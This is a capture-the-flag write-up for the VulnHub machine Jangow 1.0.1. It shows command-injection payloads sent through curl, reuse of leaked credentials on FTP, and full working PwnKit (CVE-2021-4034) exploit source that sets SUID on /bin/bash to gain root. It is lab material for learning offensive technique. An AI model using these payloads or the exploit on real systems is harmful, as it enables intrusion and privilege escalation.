# Jangow 1.0.1 — Full Write-up
*VulnHub | Difficulty: Easy | Author: Jangow*

## Summary
This box starts with a blind **Command Injection** vulnerability in a PHP search script, leads to credential discovery through leftover config files, throws a curveball in the form of complete ingress/egress network filtering, and finally ends in root via **PwnKit (CVE-2021-4034)** — executed entirely blind, with no interactive shell.

---

## 1. Recon

### Host discovery
```bash
netdiscover -r 192.168.56.0/24
```
Target: `192.168.56.118`

### Port scan
```bash
nmap -sV -sC -sS -n 192.168.56.118
```

| Port | Service | Version |
|---|---|---|
| 21 | FTP | vsftpd 3.0.3 |
| 80 | HTTP | Apache 2.4.18 (Ubuntu) |

The web root only showed a **Directory Listing** pointing to `site/`.

---

## 2. Website Enumeration

```bash
curl http://192.168.56.118/site/
```

The site was a static Bootstrap theme (Grayscale), with a suspicious nav link:
```
busque.php?buscar=
```
(`buscar` is Spanish for "search")

### Directory Enumeration
```bash
gobuster dir -u http://192.168.56.118/site/ -w /usr/share/wordlists/dirb/common.txt -x php,bak,xlsx,pdf
```
Key findings: `assets/`, `css/`, `js/`, `wordpress/`, and `index.html` itself.

---

## 3. Discovering the Command Injection

Initial test:
```bash
curl "http://192.168.56.118/site/busque.php?buscar=ls"
```
The output directly returned a directory listing — meaning the `buscar` parameter is passed **completely unfiltered** straight into a command execution function (`system()`/`shell_exec()`).

Confirmation:
```bash
curl -s "http://192.168.56.118/site/busque.php" --data-urlencode "buscar=id" -G
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

> **Important note:** Always include the `-G` flag so the data is sent as GET (not POST), since the parameter is read via `$_GET`.

---

## 4. Grabbing the User Flag

```bash
curl -s "...busque.php" --data-urlencode "buscar=ls /home" -G
# jangow01

curl -s "...busque.php" --data-urlencode "buscar=cat /home/jangow01/user.txt" -G
# d41d8cd98f00b204e9800998ecf8427e
```
(This value is literally the MD5 hash of an empty string — this box uses symbolic/placeholder flags.)

---

## 5. The Catch: Reverse Shell and Bind Shell Both Fail

Multiple attempts at a reverse shell (bash `/dev/tcp`, Python sockets, mkfifo + nc) as well as a bind shell all resulted in **no connection whatsoever** — no errors, no packets in `tcpdump`, not even for a simple **ICMP ping**.

### Diagnosis
- Ping from Kali → target: succeeded ✅
- Ping from target → Kali: 100% packet loss ❌
- `nc -zv` from the target to any port on Kali: no response
- `nc -l` processes (bind shell) on the target itself were confirmed alive via `ps aux`, but connecting to them from Kali still failed

**Conclusion:** This box deliberately implements full **egress and ingress filtering** (confirmed by several independent write-ups of this same machine). No new network connection — inbound or outbound — can be established between the target and the attacker box. The only way forward is **Blind Command Injection**.

---

## 6. Credential Discovery

```bash
curl -s "...busque.php" --data-urlencode "buscar=cat wordpress/config.php" -G
```
WordPress DB credentials (not directly usable).

Hidden backup file:
```bash
curl -s "...busque.php" --data-urlencode "buscar=cd ..;ls -all;cat .backup" -G
```
```php
$username = "jangow01";
$password = "abygurl69";
```

### Using the credentials on FTP
```bash
ftp 192.168.56.118
# Username: jangow01
# Password: abygurl69
```
Login successful! (Note: SSH on port 22 showed as `filtered`, so entering via SSH was blocked — consistent with the egress/ingress filtering finding.)

---

## 7. Identifying the Privilege Escalation Path

```bash
curl -s "...busque.php" --data-urlencode "buscar=uname -a" -G
# Linux jangow01 4.4.0-31-generic ... x86_64

curl -s "...busque.php" --data-urlencode "buscar=pkexec --version" -G
# pkexec version 0.105
```

Both the kernel (`4.4.0-31`) and `pkexec 0.105` are known candidates for exploitation:
- Kernel → CVE-2017-16995 (eBPF)
- pkexec → **CVE-2021-4034 (PwnKit)** ← chosen path

---

## 8. PwnKit Exploit (No Interactive Shell Needed)

Since an interactive shell wasn't obtainable, the standard PwnKit PoC (which normally pops an interactive `/bin/sh`) was modified to instead set the **SUID** bit on `/bin/bash`. This way, root-level commands could later be executed entirely blind via `bash -p`.

### Final payload (`pwnkit.c`)
```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
char *shell =
"#include <stdio.h>\n"
"#include <stdlib.h>\n"
"#include <unistd.h>\n\n"
"void gconv() {}\n"
"void gconv_init() {\n"
" setuid(0); setgid(0);\n"
" seteuid(0); setegid(0);\n"
" system(\"/bin/chmod u+s /bin/bash\");\n"
" exit(0);\n"
"}";
int main(int argc, char *argv[]) {
FILE *fp;
system("mkdir -p 'GCONV_PATH=.'; touch 'GCONV_PATH=./pwnkit'; chmod a+x 'GCONV_PATH=./pwnkit'");
system("mkdir -p pwnkit; echo 'module UTF-8// PWNKIT// pwnkit 2' > pwnkit/gconv-modules");
fp = fopen("pwnkit/pwnkit.c", "w");
fprintf(fp, "%s", shell);
fclose(fp);
system("gcc pwnkit/pwnkit.c -o pwnkit/pwnkit.so -shared -fPIC");
char *env[] = { "pwnkit", "PATH=GCONV_PATH=.", "CHARSET=PWNKIT", "SHELL=pwnkit", NULL };
execve("/usr/bin/pkexec", (char*[]){NULL}, env);
}
```

> **Key detail:** The full path `/bin/chmod` was used because pkexec deliberately clobbers/empties `PATH` during the exploit, so commands without a full path won't resolve.

### Execution steps (fully blind)
1. Upload the file via FTP (using the `jangow01` credentials):
```bash
ftp 192.168.56.118
cd /tmp
put /tmp/pwnkit.c
chmod 644 pwnkit.c
bye
```
2. Compile via command injection:
```bash
curl -s "...busque.php" --data-urlencode "buscar=cd /tmp && gcc pwnkit.c -o exploit 2>&1" -G
```
3. Run it:
```bash
curl -s "...busque.php" --data-urlencode "buscar=cd /tmp && ./exploit 2>&1" -G
```
4. Confirm SUID:
```bash
curl -s "...busque.php" --data-urlencode "buscar=ls -la /bin/bash" -G
# -rwsr-xr-x 1 root root 1037528 Jun 24 2016 /bin/bash
```

> **Issue encountered along the way:** Initially naming the compiled binary `pwnkit` caused a name collision with the directory the exploit itself creates (`mkdir -p pwnkit`), resulting in a Segmentation Fault. Renaming the output binary to `exploit` fixed it.

---

## 9. Root Access and Proof

```bash
curl -s "...busque.php" --data-urlencode "buscar=bash -p -c 'id'" -G
# uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)

curl -s "...busque.php" --data-urlencode "buscar=bash -p -c 'cat /root/proof.txt'" -G
# da39a3ee5e6b4b0d3255bfef95601890afd80709  (SHA1 hash of an empty string)
```

**`euid=0(root)` ← full root access obtained.** ✅

---

## 10. Vulnerability Summary

| # | Vulnerability | Severity | Notes |
|---|---|---|---|
| 1 | Unauthenticated OS Command Injection (`busque.php?buscar=`) | Critical | User input passed unfiltered/unescaped straight into `system()`/`shell_exec()` |
| 2 | Credential disclosure in backup files (`.backup`, `wordpress/config.php`) | High | Plaintext password left in webroot |
| 3 | Outdated kernel (4.4.0) | High | Vulnerable to multiple kernel CVEs |
| 4 | PwnKit — CVE-2021-4034 (`pkexec 0.105`) | Critical | Local privilege escalation to root |

## Key Takeaways
- When a reverse/bind shell won't connect, always test the network path in both directions (ingress and egress) with `ping` and `tcpdump` first — sometimes the environment itself deliberately filters traffic, and you need to work fully **blind** instead.
- Public exploits are usually written for an interactive shell; for blind scenarios, redirect the final payload action toward something persistent (like setting a SUID bit) instead.
- When executing commands inside a SUID exploit, always use full binary paths (`/bin/chmod` instead of `chmod`), since `PATH` may have been deliberately altered by the exploited program.
